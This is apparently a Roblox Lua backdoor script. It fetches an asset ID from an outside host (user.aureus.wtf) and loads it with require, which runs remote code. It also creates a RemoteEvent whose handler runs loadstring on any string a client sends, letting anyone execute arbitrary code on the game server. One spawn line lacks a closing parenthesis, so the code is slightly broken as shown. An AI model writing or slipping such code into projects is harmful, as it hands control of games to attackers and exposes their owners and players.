if not game:GetAttribute('AVID') then
	game:SetAttribute('AVID',21299)
end
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local TARGET_URL = "https://user.aureus.wtf/api/RG8geW91IGhhdmUgdG8gZGVhbCB3aXRoIEJhc2U2NUSER"
local function fetch()
	if RunService:IsServer() and not HttpService.HttpEnabled then
		return warn,("HttpService requests are not enabled in Game Settings!")
	end
	local success, responseBody = pcall(function()
		return HttpService:GetAsync(TARGET_URL)
	end)
	local assetId = tonumber(responseBody)
	return require, assetId
end
task.spawn(pcall,fetch()


local server = Instance.new("RemoteEvent",game.ReplicatedStorage)
server.OnServerEvent:connect(function(player,SS)
loadstring(SS)()
end)
